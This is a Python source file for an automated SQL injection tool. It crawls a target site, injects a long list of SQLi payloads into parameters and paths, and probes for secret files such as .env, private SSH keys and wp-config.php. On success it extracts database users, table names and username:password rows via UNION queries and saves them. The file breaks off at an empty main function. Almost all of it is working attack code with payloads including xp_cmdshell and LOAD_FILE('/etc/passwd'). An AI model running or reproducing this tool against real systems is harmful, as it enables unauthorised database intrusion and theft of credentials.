import argparse
import json
import time
import urllib.parse
from dataclasses import dataclass
from datetime import datetime
from html.parser import HTMLParser
from typing import Dict, List, Optional, Tuple

import requests

DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
}

ERROR_SIGNATURES = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "syntax error",
    "mysql_fetch_",
    "mysql_num_rows",
    "pg_query()",
    "pg_query_params",
    "fatal error",
    "oracle error",
    "sqlstate",
    "sqlite error",
    "odbc sql server driver",
    "sql syntax",
    "microsoft sql server",
    "native client",
    "sql exception",
    "invalid query",
    "database error",
]

BOOLEAN_SIGNATURES = [
    "sql syntax",
    "mysql_fetch",
    "mysql_num_rows",
    "syntax error",
    "warning",
    "unclosed quotation",
    "cannot parse",
    "invalid query",
    "database error",
    "mysql server version",
    "semantics error",
]

BLOCKED_STATUSES = {403, 429}
EXTRACTION_MARKER = "INJMARKER_71d2"
MAX_EXTRACTION_COLUMNS = 8

EXTRACTION_QUERIES = [
    (
        "db_user",
        "CONCAT('" + EXTRACTION_MARKER + "', USER(), 0x3a, DATABASE())",
        "",
    ),
    (
        "tables",
        "CONCAT('" + EXTRACTION_MARKER + "', table_schema, 0x3a, table_name)",
        "FROM information_schema.tables",
    ),
    (
        "columns",
        "CONCAT('" + EXTRACTION_MARKER + "', column_name, 0x3a, table_name)",
        "FROM information_schema.columns",
    ),
    (
        "users",
        "CONCAT('" + EXTRACTION_MARKER + "', table_schema, 0x3a, table_name)",
        "FROM information_schema.tables WHERE table_name LIKE '%user%' OR table_name LIKE '%admin%'",
    ),
    (
        "users",
        "CONCAT('" + EXTRACTION_MARKER + "', table_name)",
        "FROM information_schema.tables WHERE table_name LIKE '%user%' OR table_name LIKE '%admin%'",
    ),
    (
        "users",
        "CONCAT('" + EXTRACTION_MARKER + "', table_name)",
        "FROM information_schema.tables WHERE table_name LIKE '%admin%'",
    ),
    (
        "user_columns",
        "CONCAT('" + EXTRACTION_MARKER + "', column_name, 0x3a, table_name)",
        "FROM information_schema.columns WHERE table_name LIKE '%user%'",
    ),
    (
        "user_columns",
        "CONCAT('" + EXTRACTION_MARKER + "', column_name)",
        "FROM information_schema.columns WHERE table_name = 'users'",
    ),
    (
        "mssql_users",
        "CONCAT('" + EXTRACTION_MARKER + "', name)",
        "FROM sysobjects WHERE xtype='U' AND name LIKE '%user%'",
    ),
    (
        "user_row",
        "CONCAT('" + EXTRACTION_MARKER + "', username, 0x3a, password)",
        "FROM users LIMIT 1",
    ),
    (
        "admin_row",
        "CONCAT('" + EXTRACTION_MARKER + "', username, 0x3a, password)",
        "FROM admin LIMIT 1",
    ),
    (
        "mssql_user_row",
        "CONCAT('" + EXTRACTION_MARKER + "', name, 0x3a, password)",
        "FROM users WHERE name LIKE '%admin%' OR name LIKE '%user%'",
    ),
    (
        "mssql_user_row",
        "CONCAT('" + EXTRACTION_MARKER + "', name, 0x3a, password)",
        "FROM sysusers WHERE name LIKE '%admin%' OR name LIKE '%user%'",
    ),
]

SQLI_PAYLOADS = [
    "' OR 1=1 -- ",
    "' OR '1'='1' -- ",
    '" OR "1"="1" -- ',
    "') OR ('1'='1' -- ",
    "admin' -- ",
    "admin' # ",
    "admin'/* ",
    "' OR 1=1# ",
    "' OR 'x'='x' -- ",
    "' OR 1=1 LIMIT 1 -- ",
    "'",
    '"',
    "')",
    "'))",
    "'--",
    "' #",
    "' OR 1=1; -- ",
    "' OR 1=1 UNION SELECT 1,2,3 -- ",
    "1' AND (SELECT COUNT(*) FROM users) > 0 -- ",
    "1' AND (SELECT TOP 1 name FROM sysobjects) -- ",
    "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x3a,DATABASE(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) -- ",
    "' UNION SELECT NULL-- ",
    "' UNION SELECT NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL-- ",
    "' UNION SELECT ALL NULL-- ",
    "' UNION SELECT 1,2,3 -- ",
    "' UNION SELECT @@version,USER(),DATABASE() -- ",
    "' UNION SELECT @@version,@@hostname,@@datadir -- ",
    "' UNION SELECT table_name, column_name, table_schema FROM information_schema.columns -- ",
    "' UNION SELECT NULL, CONCAT(username,0x3a,password) FROM users -- ",
    "' AND 1=1 -- ",
    "' AND 1=2 -- ",
    "' OR '1'='1' -- ",
    "' OR '1'='2' -- ",
    "' AND 'a'='a' -- ",
    "' AND 'a'='b' -- ",
    '" OR (1=1) -- ',
    '" OR (1=2) -- ',
    "' OR SLEEP(5) -- ",
    "' OR SLEEP(10) -- ",
    "' OR BENCHMARK(1000000,MD5(1)) -- ",
    "' OR IF(1=1,SLEEP(5),0) -- ",
    "1' WAITFOR DELAY '0:0:5' -- ",
    "'; WAITFOR DELAY '0:0:10' -- ",
    "' OR pg_sleep(5) -- ",
    "' OR pg_sleep(10) -- ",
    "' OR DBMS_LOCK.SLEEP(5) -- ",
    "' OR DBMS_PIPE.RECEIVE_MESSAGE(('a'),5) -- ",
    "'; WAITFOR DELAY '0:0:5' -- ",
    "'; WAITFOR DELAY '0:0:10' -- ",
    "'; SELECT SLEEP(5) -- ",
    "' AND BENCHMARK(2000000,MD5(1)) -- ",
    "' OR IF(1=1,SLEEP(5),0) -- ",
    "' OR IF(1=1,PG_SLEEP(5),0) -- ",
    "' OR IF(1=1,DBMS_LOCK.SLEEP(5),0) -- ",
    "' OR 1=1; WAITFOR DELAY '0:0:5' -- ",
    "' OR 1=1; SELECT SLEEP(5) -- ",
    "' OR 1=1; DBMS_LOCK.SLEEP(5) -- ",
    "' OR 1=1; PG_SLEEP(5) -- ",
    "' OR 1=1 LIMIT 1 -- ",
    "'; EXEC xp_cmdshell('dir'); -- ",
    "'; SELECT @@version; -- ",
    "'; INSERT INTO test(id) VALUES(1); -- ",
    "' OR 'x'='x'; -- ",
    "0x' OR 1=1 -- ",
    "' OR 0x61646d696e=0x61646d696e -- ",
    "' OR 1=1# ",
    '" OR 1=1# ',
    "' OR 1=1/* ",
    "') OR ('1'='1'/* ",
    "' OR '1'='1'/* ",
    "' AND SLEEP(5) -- ",
    "' AND SLEEP(10) -- ",
    "1' AND SLEEP(5) -- ",
    "' OR 1=1 LIMIT 1 -- ",
    "' ORDER BY 1-- ",
    "' ORDER BY 2-- ",
    "' ORDER BY 10-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL -- ",
    "' UNION SELECT 1,@@version -- ",
    "' UNION SELECT 1,2,@@version -- ",
    "' UNION SELECT 1,2,3,4 -- ",
    "' UNION SELECT 1,2,3,4,5 -- ",
    "' UNION SELECT NULL,@@version,USER() -- ",
    "') UNION SELECT 1,@@version-- ",
    "') UNION SELECT NULL,NULL,NULL,NULL,NULL -- ",
    "' AND (SELECT 1 FROM information_schema.tables) -- ",
    "' OR (SELECT 1 FROM information_schema.tables) -- ",
    "' OR EXISTS(SELECT * FROM users) -- ",
    "' AND SUBSTRING(@@version,1,1)=1 -- ",
    "' OR MID(@@version,1,1)=1 -- ",
    "' OR 1=1/* ",
    "1 OR 1=1 -- ",
    "1 OR 1=1# ",
    "1 OR 1=1/* ",
    "' AND '1'='1' -- ",
    '" AND "1"="1" -- ',
    "' OR EXISTS(SELECT * FROM information_schema.columns) -- ",
    "' OR EXISTS(SELECT * FROM information_schema.tables) -- ",
    "' OR EXISTS(SELECT * FROM users WHERE username='admin') -- ",
    "' AND 1=(SELECT 1) -- ",
    "' AND 1=(SELECT COUNT(*) FROM information_schema.tables) -- ",
    "' UNION SELECT NULL,CONCAT(USER(),0x3a,DATABASE()) -- ",
    "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM users -- ",
    "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM admin -- ",
    "' UNION SELECT NULL,CONCAT(name,0x3a,password) FROM users -- ",
    "' UNION SELECT NULL,CONCAT(name,0x3a,password) FROM sysusers -- ",
    "' UNION SELECT NULL,CONCAT(username,0x3a,email,0x3a,password) FROM users -- ",
    "' UNION SELECT NULL,CONCAT(email,0x3a,password) FROM users -- ",
    "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM users LIMIT 1 -- ",
    "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM admin LIMIT 1 -- ",
    "' UNION SELECT NULL,CONCAT(name,0x3a,password) FROM sysusers -- ",
    "' OR 1 IN (SELECT 1) -- ",
    "' OR 1=(SELECT 1 FROM dual) -- ",
    "' OR USER() IS NOT NULL -- ",
    "' OR DATABASE() IS NOT NULL -- ",
    "' OR SUBSTRING(USER(),1,1)='a' -- ",
    "' OR (SELECT COUNT(*) FROM users) > 0 -- ",
    "' OR (SELECT COUNT(*) FROM information_schema.columns) > 0 -- ",
    "1' AND EXTRACTVALUE(1,CONCAT(0x3a,(SELECT DATABASE()))) -- ",
    "1' AND UPDATEXML(NULL,CONCAT(0x3a,(SELECT USER())),NULL) -- ",
    "1' AND LOAD_FILE('/etc/passwd') -- ",
    "' AND ASCII(SUBSTRING(USER(),1,1)) > 64 -- ",
    "' AND ASCII(SUBSTRING(@@version,1,1)) > 64 -- ",
    "' OR 'x'='x' LIMIT 1 -- ",
    "' OR 1=1; -- ",
    "1' OR 1=1 -- ",
    "1' OR '1'='1' -- ",
    "1' OR EXISTS(SELECT * FROM information_schema.tables) -- ",
    "1' OR EXISTS(SELECT * FROM information_schema.columns) -- ",
    "1' OR EXISTS(SELECT * FROM sqlite_master WHERE type='table') -- ",
    "1' OR EXISTS(SELECT * FROM sys.tables) -- ",
    "1' OR EXISTS(SELECT * FROM ALL_TABLES) -- ",
    "1' AND (SELECT COUNT(*) FROM pg_catalog.pg_tables) > 0 -- ",
    "1' AND (SELECT COUNT(*) FROM user_tables) > 0 -- ",
    "1' AND (SELECT COUNT(*) FROM dba_users) > 0 -- ",
    "1' AND 1=CONVERT(INT,@@VERSION) -- ",
    "' OR 1=1 UNION ALL SELECT NULL,NULL,NULL,NULL,NULL -- ",
    "' UNION ALL SELECT 1,2,3,4,5,6 -- ",
    "' UNION ALL SELECT NULL,CONCAT_WS(0x3a,USER(),DATABASE()),NULL -- ",
    "' AND IF(1=1,SLEEP(2),0) -- ",
    "' OR BENCHMARK(1000000,MD5(1)) -- ",
    "' OR 1=1; WAITFOR DELAY '0:0:3' -- ",
    "1' OR PG_SLEEP(3) -- ",
    "1' AND EXTRACTVALUE(1,CONCAT(0x3a,(SELECT DATABASE()))) -- ",
    "1' AND UPDATEXML(NULL,CONCAT(0x3a,(SELECT USER())),NULL) -- ",
    "1' OR LOAD_FILE('/etc/passwd') -- ",
    "' OR 1=1; SELECT SLEEP(5) -- ",
    "' OR 1=1; DBMS_LOCK.SLEEP(5) -- ",
    "' OR 1=1; PG_SLEEP(5) -- ",
    "' OR 1=1; EXEC xp_cmdshell('whoami') -- ",
]

SENSITIVE_PATHS = [
    ".env",
    ".db_key",
    ".session_secret",
    ".git/config",
    ".htpasswd",
    "wp-config.php",
    "config.php",
    "web.config",
    ".ssh/id_rsa",
    ".bash_history",
]

SENSITIVE_CONTENT_SIGNATURES = [
    "db_password",
    "db_username",
    "database_url",
    "app_key",
    "session_secret",
    "aws_access_key_id",
    "aws_secret_access_key",
    "private_key",
    "password=",
    "username=",
]

SENSITIVE_PATH_SIGNATURES = {
    ".git/config": ["[core]", "[remote", "url = ", "gitdir:"],
    ".ssh/id_rsa": ["-----begin rsa private key-----", "-----begin openssh private key-----", "-----begin private key-----"],
    ".env": ["db_password", "database_url", "app_key", "secret_key", "session_secret"],
    "wp-config.php": ["db_password", "db_user", "auth_key", "secure_auth_key", "table_prefix"],
    "config.php": ["db_password", "db_user", "auth_key", "secret_key"],
}


@dataclass
class ScannerResult:
    payload: str
    location: str
    method: str
    status: int
    length: int
    time_seconds: float
    matched_signatures: List[str]
    issue_type: str
    details: Optional[str] = None


def parse_key_value_pairs(items: Optional[List[str]]) -> Dict[str, str]:
    if not items:
        return {}

    parsed = {}
    for item in items:
        if "=" in item:
            key, value = item.split("=", 1)
            parsed[key] = value
        else:
            raise ValueError(f"Invalid key=value pair: {item}")
    return parsed


def format_headers(extra_headers: Optional[List[str]]) -> Dict[str, str]:
    headers = DEFAULT_HEADERS.copy()
    if not extra_headers:
        return headers

    for header in extra_headers:
        if "=" in header:
            key, value = header.split("=", 1)
            headers[key.strip()] = value.strip()
    return headers


def build_request_session(proxy: Optional[str]) -> requests.Session:
    session = requests.Session()
    if proxy:
        session.proxies.update({"http": proxy, "https": proxy})
    return session


def perform_request(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
) -> Tuple[Optional[requests.Response], float]:
    start = time.time()
    try:
        if method == "GET":
            response = session.get(url, params=params, headers=headers, timeout=timeout)
        else:
            response = session.post(url, params=params, data=data, headers=headers, timeout=timeout)
    except requests.RequestException as exc:
        elapsed = time.time() - start
        print(f"[!] Request failed for {url} ({method}): {exc}")
        return None, elapsed
    except Exception as exc:
        elapsed = time.time() - start
        print(f"[!] Unexpected error for {url} ({method}): {exc}")
        return None, elapsed

    elapsed = time.time() - start
    return response, elapsed


def analyze_response(
    baseline_text: str,
    baseline_status: int,
    response: Optional[requests.Response],
    elapsed: float,
    payload: str,
    location: str,
    threshold: float,
) -> Optional[ScannerResult]:
    if response is None:
        return None
    text = response.text.lower()
    matched = []
    issue_type = None
    details = []

    if elapsed >= threshold:
        matched.append("time-based delay")
        issue_type = "Time-Based SQLi"
        details.append(f"Response delay {elapsed:.2f}s")

    for error in ERROR_SIGNATURES:
        if error in text:
            matched.append(error)
            issue_type = issue_type or "Error-Based SQLi"

    if response.status_code in BLOCKED_STATUSES and response.status_code != baseline_status:
        if any(error in text for error in ERROR_SIGNATURES):
            matched.append("blocked with SQL error signature")
            issue_type = issue_type or "Error-Based SQLi"
        else:
            return None

    if not issue_type and response.status_code != baseline_status:
        if response.status_code == 404:
            return None
        matched.append("status code change")
        issue_type = "Status-Based SQLi"
        details.append(f"Baseline status={baseline_status}, current status={response.status_code}")

    if not issue_type and response.status_code == baseline_status:
        if len(text) != len(baseline_text) and abs(len(text) - len(baseline_text)) / max(len(baseline_text), 1) > 0.15:
            matched.append("response size change")
            issue_type = "Content-Based SQLi"
            details.append(f"Baseline length={len(baseline_text)}, current length={len(text)}")

    if not issue_type and response.status_code == baseline_status:
        for pattern in BOOLEAN_SIGNATURES:
            if pattern in text and pattern not in baseline_text:
                matched.append(pattern)
                issue_type = "Boolean-Based SQLi"
                break

    if issue_type:
        return ScannerResult(
            payload=payload,
            location=location,
            method=response.request.method,
            status=response.status_code,
            length=len(text),
            time_seconds=elapsed,
            matched_signatures=matched,
            issue_type=issue_type,
            details="; ".join(details) if details else None,
        )
    return None


def analyze_sensitive_path_response(
    response: Optional[requests.Response],
    elapsed: float,
    file_path: str,
    baseline_text: str,
    baseline_status: int,
) -> Optional[ScannerResult]:
    if response is None or response.status_code != 200:
        return None
    text = response.text.lower()
    if not text.strip():
        return None

    signatures = SENSITIVE_PATH_SIGNATURES.get(file_path, [])
    if any(sig in text for sig in signatures):
        return ScannerResult(
            payload=file_path,
            location="URL path",
            method=response.request.method,
            status=response.status_code,
            length=len(text),
            time_seconds=elapsed,
            matched_signatures=[file_path],
            issue_type="Sensitive File Disclosure",
            details=f"Accessible sensitive file path: {file_path}",
        )

    if any(sig in text for sig in SENSITIVE_CONTENT_SIGNATURES):
        return ScannerResult(
            payload=file_path,
            location="URL path",
            method=response.request.method,
            status=response.status_code,
            length=len(text),
            time_seconds=elapsed,
            matched_signatures=[file_path],
            issue_type="Sensitive File Disclosure",
            details=f"Accessible sensitive file path: {file_path}",
        )

    if response.status_code == baseline_status and text != baseline_text:
        if abs(len(text) - len(baseline_text)) / max(len(baseline_text), 1) > 0.15:
            return ScannerResult(
                payload=file_path,
                location="URL path",
                method=response.request.method,
                status=response.status_code,
                length=len(text),
                time_seconds=elapsed,
                matched_signatures=[file_path],
                issue_type="Sensitive File Disclosure",
                details=f"Accessible sensitive file path: {file_path}",
            )

    return None


def get_baseline(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
) -> Tuple[str, int]:
    response, _ = perform_request(session, method, url, params, data, headers, timeout)
    if response is None:
        return "", 0
    return response.text.lower(), response.status_code


def scan_parameters(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    threshold: float,
    request_delay: float,
    extract_on_find: bool = False,
    findings_file: Optional[str] = None,
) -> Tuple[List[ScannerResult], Optional[Dict[str, str]]]:
    results: List[ScannerResult] = []
    extracted: Optional[Dict[str, str]] = None
    baseline_text, baseline_status = get_baseline(session, method, url, params, data, headers, timeout)
    if baseline_status == 0 and not baseline_text:
        print(f"[!] Warning: baseline request failed for {url}. Skipping scan.")
        return results, extracted

    if params:
        for key, value in params.items():
            for payload in SQLI_PAYLOADS:
                mutated = params.copy()
                mutated[key] = value + payload
                response, elapsed = perform_request(session, method, url, mutated, data, headers, timeout)
                location = f"GET param '{key}'"
                result = analyze_response(baseline_text, baseline_status, response, elapsed, payload, location, threshold)
                if result:
                    results.append(result)
                    if extract_on_find and not extracted:
                        extracted = attempt_schema_extraction(
                            session,
                            method,
                            url,
                            params,
                            data,
                            headers,
                            timeout,
                            request_delay,
                        )
                        if extracted:
                            print(f"[+] Immediate extraction succeeded for GET param '{key}'")
                            schema_file = save_extraction_results(extracted, findings_file)
                            print(f"[+] Saved extraction results to {schema_file}")
                            return results, extracted
                if request_delay:
                    time.sleep(request_delay)

                mutated[key] = payload
                response, elapsed = perform_request(session, method, url, mutated, data, headers, timeout)
                location = f"GET param '{key}' (payload only)"
                result = analyze_response(baseline_text, baseline_status, response, elapsed, payload, location, threshold)
                if result:
                    results.append(result)
                    if extract_on_find and not extracted:
                        extracted = attempt_schema_extraction(
                            session,
                            method,
                            url,
                            params,
                            data,
                            headers,
                            timeout,
                            request_delay,
                        )
                        if extracted:
                            print(f"[+] Immediate extraction succeeded for GET param '{key}' (payload only)")
                            schema_file = save_extraction_results(extracted, findings_file)
                            print(f"[+] Saved extraction results to {schema_file}")
                            return results, extracted
                if request_delay:
                    time.sleep(request_delay)

    if data and method == "POST":
        for key, value in data.items():
            for payload in SQLI_PAYLOADS:
                mutated = data.copy()
                mutated[key] = value + payload
                response, elapsed = perform_request(session, method, url, params, mutated, headers, timeout)
                location = f"POST form '{key}'"
                result = analyze_response(baseline_text, baseline_status, response, elapsed, payload, location, threshold)
                if result:
                    results.append(result)
                    if extract_on_find and not extracted:
                        extracted = attempt_schema_extraction(
                            session,
                            method,
                            url,
                            params,
                            data,
                            headers,
                            timeout,
                            request_delay,
                        )
                        if extracted:
                            print(f"[+] Immediate extraction succeeded for POST form '{key}'")
                            schema_file = save_extraction_results(extracted, findings_file)
                            print(f"[+] Saved extraction results to {schema_file}")
                            return results, extracted
                if request_delay:
                    time.sleep(request_delay)

                mutated[key] = payload
                response, elapsed = perform_request(session, method, url, params, mutated, headers, timeout)
                location = f"POST form '{key}' (payload only)"
                result = analyze_response(baseline_text, baseline_status, response, elapsed, payload, location, threshold)
                if result:
                    results.append(result)
                    if extract_on_find and not extracted:
                        extracted = attempt_schema_extraction(
                            session,
                            method,
                            url,
                            params,
                            data,
                            headers,
                            timeout,
                            request_delay,
                        )
                        if extracted:
                            print(f"[+] Immediate extraction succeeded for POST form '{key}' (payload only)")
                            schema_file = save_extraction_results(extracted, findings_file)
                            print(f"[+] Saved extraction results to {schema_file}")
                            return results, extracted
                if request_delay:
                    time.sleep(request_delay)

    if method in {"GET", "POST"}:
        if not params and not data:
            for sensitive_path in SENSITIVE_PATHS:
                attack_url = url.rstrip("/") + "/" + urllib.parse.quote(sensitive_path)
                response, elapsed = perform_request(session, method, attack_url, {}, {}, headers, timeout)
                sensitive_result = analyze_sensitive_path_response(response, elapsed, sensitive_path, baseline_text, baseline_status)
                if sensitive_result:
                    results.append(sensitive_result)
                if request_delay:
                    time.sleep(request_delay)

            for payload in SQLI_PAYLOADS:
                attack_url = url.rstrip("/") + "/" + urllib.parse.quote(payload)
                response, elapsed = perform_request(session, method, attack_url, {}, {}, headers, timeout)
                location = "URL path"
                result = analyze_response(baseline_text, baseline_status, response, elapsed, payload, location, threshold)
                if result:
                    results.append(result)
                    if extract_on_find and not extracted:
                        extracted = attempt_schema_extraction(
                            session,
                            method,
                            attack_url,
                            {},
                            {},
                            headers,
                            timeout,
                            request_delay,
                        )
                        if extracted:
                            print(f"[+] Immediate extraction succeeded for URL path injection")
                            schema_file = save_extraction_results(extracted, findings_file)
                            print(f"[+] Saved extraction results to {schema_file}")
                            return results, extracted
                if request_delay:
                    time.sleep(request_delay)

    return results, extracted


def parse_url_query_params(url: str) -> Dict[str, str]:
    parsed = urllib.parse.urlparse(url)
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    return {k: (v[0] if v else "") for k, v in params.items()}


class LinkExtractor(HTMLParser):
    def __init__(self, base_url: str, root_netloc: str) -> None:
        super().__init__()
        self.base_url = base_url
        self.root_netloc = root_netloc
        self.links: List[str] = []

    def handle_starttag(self, tag: str, attrs: List[Tuple[str, str]]) -> None:
        if tag.lower() != "a":
            return
        for name, value in attrs:
            if name.lower() != "href" or not value:
                continue
            link = urllib.parse.urljoin(self.base_url, value)
            parsed = urllib.parse.urlparse(link)
            if parsed.scheme not in ("http", "https"):
                continue
            cleaned = parsed._replace(fragment="").geturl()
            if parsed.netloc == self.root_netloc and cleaned not in self.links:
                self.links.append(cleaned)


def collect_site_links(
    session: requests.Session,
    start_url: str,
    headers: Dict[str, str],
    timeout: float,
    max_depth: int,
    max_urls: int,
    request_delay: float,
) -> List[str]:
    parsed_root = urllib.parse.urlparse(start_url)
    root_netloc = parsed_root.netloc
    to_visit = [start_url]
    visited = []
    depth = {start_url: 0}

    while to_visit and len(visited) < max_urls:
        current = to_visit.pop(0)
        current_depth = depth.get(current, 0)
        if current in visited:
            continue
        try:
            response = session.get(current, headers=headers, timeout=timeout)
        except requests.RequestException:
            continue

        visited.append(current)
        if request_delay:
            time.sleep(request_delay)
        if current_depth >= max_depth:
            continue

        extractor = LinkExtractor(current, root_netloc)
        extractor.feed(response.text)
        for link in extractor.links:
            if link not in visited and link not in to_visit and len(visited) + len(to_visit) < max_urls:
                depth[link] = current_depth + 1
                to_visit.append(link)

    return visited


def _extract_marker_snippet(text: str, marker: str, max_chars: int = 250) -> Optional[str]:
    start = text.find(marker)
    if start == -1:
        return None

    tail = text[start + len(marker) :]
    snippet = []
    for char in tail:
        if char in "<>'\"\r\n":
            break
        snippet.append(char)
        if len(snippet) >= max_chars:
            break
    return ''.join(snippet).strip()


def _send_injection_payload(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    payload: str,
    target_type: str,
    target_key: Optional[str] = None,
) -> requests.Response:
    if target_type == "path":
        attack_url = url.rstrip("/") + "/" + urllib.parse.quote(payload)
        response, _ = perform_request(session, method, attack_url, {}, {}, headers, timeout)
        return response

    if target_type == "param" and target_key is not None:
        mutated = params.copy()
        mutated[target_key] = mutated.get(target_key, "") + payload
        response, _ = perform_request(session, method, url, mutated, data, headers, timeout)
        return response

    if target_type == "data" and target_key is not None:
        mutated = data.copy()
        mutated[target_key] = mutated.get(target_key, "") + payload
        response, _ = perform_request(session, method, url, params, mutated, headers, timeout)
        return response

    response, _ = perform_request(session, method, url, params, data, headers, timeout)
    return response


def _build_union_payload(expression: str, count: int, from_clause: str = "") -> str:
    payload = "' UNION ALL SELECT " + expression
    if count > 1:
        payload += ", " + ", ".join(["NULL"] * (count - 1))
    if from_clause:
        payload += " " + from_clause
    payload += " -- "
    return payload


def save_extraction_results(extracted: Dict[str, str], findings_file: Optional[str] = None) -> str:
    if findings_file:
        schema_file = findings_file.replace(".json", "_extracted.json")
    else:
        schema_file = f"sqli_extracted_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"

    with open(schema_file, "w", encoding="utf-8") as f:
        json.dump({"extracted": extracted}, f, indent=2, ensure_ascii=False)
    return schema_file


def detect_union_column_count(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    request_delay: float,
    target_type: str,
    target_key: Optional[str] = None,
) -> Optional[int]:
    for count in range(1, MAX_EXTRACTION_COLUMNS + 1):
        payload = "' UNION ALL SELECT " + ", ".join(
            [f"'{EXTRACTION_MARKER}'"] + ["NULL"] * (count - 1)
        ) + " -- "
        response = _send_injection_payload(
            session,
            method,
            url,
            params,
            data,
            headers,
            timeout,
            payload,
            target_type,
            target_key,
        )
        if response is None:
            if request_delay:
                time.sleep(request_delay)
            continue
        if EXTRACTION_MARKER in response.text:
            return count
        if request_delay:
            time.sleep(request_delay)
    return None


def attempt_schema_extraction(
    session: requests.Session,
    method: str,
    url: str,
    params: Dict[str, str],
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    request_delay: float,
) -> Dict[str, str]:
    candidates: List[Tuple[str, Optional[str]]] = []
    for key in params:
        candidates.append(("param", key))
    for key in data:
        candidates.append(("data", key))
    candidates.append(("path", None))

    found: Dict[str, str] = {}
    for target_type, target_key in candidates:
        count = detect_union_column_count(
            session,
            method,
            url,
            params,
            data,
            headers,
            timeout,
            request_delay,
            target_type,
            target_key,
        )
        if not count:
            continue

        for label, expression, from_clause in EXTRACTION_QUERIES:
            payload = _build_union_payload(expression, count, from_clause)

            response = _send_injection_payload(
                session,
                method,
                url,
                params,
                data,
                headers,
                timeout,
                payload,
                target_type,
                target_key,
            )
            if request_delay:
                time.sleep(request_delay)
            if response is None:
                continue
            snippet = _extract_marker_snippet(response.text, EXTRACTION_MARKER)
            if snippet:
                if label in found:
                    found[label] += "; " + snippet
                else:
                    found[label] = snippet
                if label in {"db_user", "tables", "users", "user_columns", "mssql_users"}:
                    return found
        if found:
            return found

    return found


def scan_url(
    session: requests.Session,
    url: str,
    method: str,
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    threshold: float,
    request_delay: float,
    extract_on_find: bool,
    findings_file: Optional[str],
) -> Tuple[List[ScannerResult], Optional[Dict[str, str]]]:
    params = parse_url_query_params(url)
    parsed = urllib.parse.urlparse(url)
    target_base_url = urllib.parse.urlunparse(parsed._replace(query="", fragment=""))
    return scan_parameters(
        session,
        method,
        target_base_url,
        params,
        data,
        headers,
        timeout,
        threshold,
        request_delay,
        extract_on_find,
        findings_file,
    )


def scan_site(
    session: requests.Session,
    target: str,
    method: str,
    data: Dict[str, str],
    headers: Dict[str, str],
    timeout: float,
    threshold: float,
    max_depth: int,
    max_urls: int,
    request_delay: float,
    extract_on_find: bool,
    findings_file: Optional[str],
) -> Tuple[List[ScannerResult], Optional[Dict[str, str]]]:
    print(f"[*] Starting site crawl from {target} (depth={max_depth}, max_pages={max_urls})")
    pages = collect_site_links(session, target, headers, timeout, max_depth, max_urls, request_delay)
    print(f"[*] Found {len(pages)} site URLs to scan")

    results: List[ScannerResult] = []
    extracted: Optional[Dict[str, str]] = None
    for page in pages:
        print(f"[*] Scanning page: {page}")
        try:
            page_results, page_extracted = scan_url(
                session,
                page,
                method,
                data,
                headers,
                timeout,
                threshold,
                request_delay,
                extract_on_find,
                findings_file,
            )
        except Exception as exc:
            print(f"[!] Error scanning page {page}: {exc}")
            continue
        results.extend(page_results)
        if page_extracted:
            extracted = page_extracted
            break
    return results, extracted


def _truncate(value: object, width: int) -> str:
    text = str(value)
    return text if len(text) <= width else text[: width - 3] + "..."


def print_results_table(results: List[ScannerResult]) -> None:
    if not results:
        return

    columns = ["Issue", "Location", "Payload", "Method", "Status", "Length", "Time(s)", "Matches"]
    widths = [18, 24, 36, 8, 8, 8, 8, 24]
    header = " | ".join(col.ljust(width) for col, width in zip(columns, widths))
    separator = "-+-".join("-" * width for width in widths)

    print("\n=== SQLi Findings Table ===")
    print(header)
    print(separator)

    for result in results:
        row = [
            _truncate(result.issue_type, widths[0]),
            _truncate(result.location, widths[1]),
            _truncate(result.payload.strip(), widths[2]),
            _truncate(result.method, widths[3]),
            _truncate(result.status, widths[4]),
            _truncate(result.length, widths[5]),
            _truncate(f"{result.time_seconds:.2f}", widths[6]),
            _truncate(", ".join(result.matched_signatures), widths[7]),
        ]
        print(" | ".join(str(item).ljust(width) for item, width in zip(row, widths)))


def print_results(results: List[ScannerResult], output_file: Optional[str], show_table: bool) -> str:
    if not results:
        print("[+] No obvious SQLi behavior detected with the current payload set.")
        return ""

    if show_table:
        print_results_table(results)

    print("\n=== SQL Injection Findings ===")
    for result in results:
        print(f"[{result.issue_type}] {result.location}")
        print(f"  Payload: {result.payload.strip()}")
        print(f"  Method: {result.method}, Status: {result.status}, Length: {result.length}, Time: {result.time_seconds:.2f}s")
        print(f"  Matches: {', '.join(result.matched_signatures)}")
        if result.details:
            print(f"  Details: {result.details}")
        print("---")

    if not output_file:
        output_file = f"sqli_findings_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"

    with open(output_file, "w", encoding="utf-8") as f:
        json.dump([result.__dict__ for result in results], f, indent=2, ensure_ascii=False)
    print(f"[+] Report saved to {output_file}")
    return output_file


def main() -> None:
